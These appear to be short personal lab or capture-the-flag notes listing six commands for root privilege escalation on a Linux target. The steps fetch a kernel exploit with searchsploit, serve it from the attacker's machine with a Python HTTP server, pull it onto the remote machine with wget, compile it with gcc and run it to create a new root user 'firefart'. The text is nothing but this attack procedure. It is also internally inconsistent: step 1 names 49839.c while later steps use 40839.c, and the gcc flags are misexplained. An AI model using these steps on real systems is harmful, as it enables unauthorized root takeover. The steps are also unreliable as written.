Root escalation method:

1: PC: searchsploit -m 49839.c  - downloads the specified exploit to the machine  

2: python3 -m http.server 8086  - has the machine act as a server at the specified port, open to http requests.

3: Remomte Machine (RM): wget http://10.0.99.103:8086/40839.c - Downloads the specified file at the listed server (our pc)

4: gcc 40839.c -o cow -lpthread -lcrypt  - Compiles the code, ignoring errors stemming from the dashed lines/functions?. 

5: ./cow  - runs the compiled code, creating a new root user "firefart" with a password of your choosing. 

6: you can now log into the new root user with the password you specified. use "id" to see the privileges. 

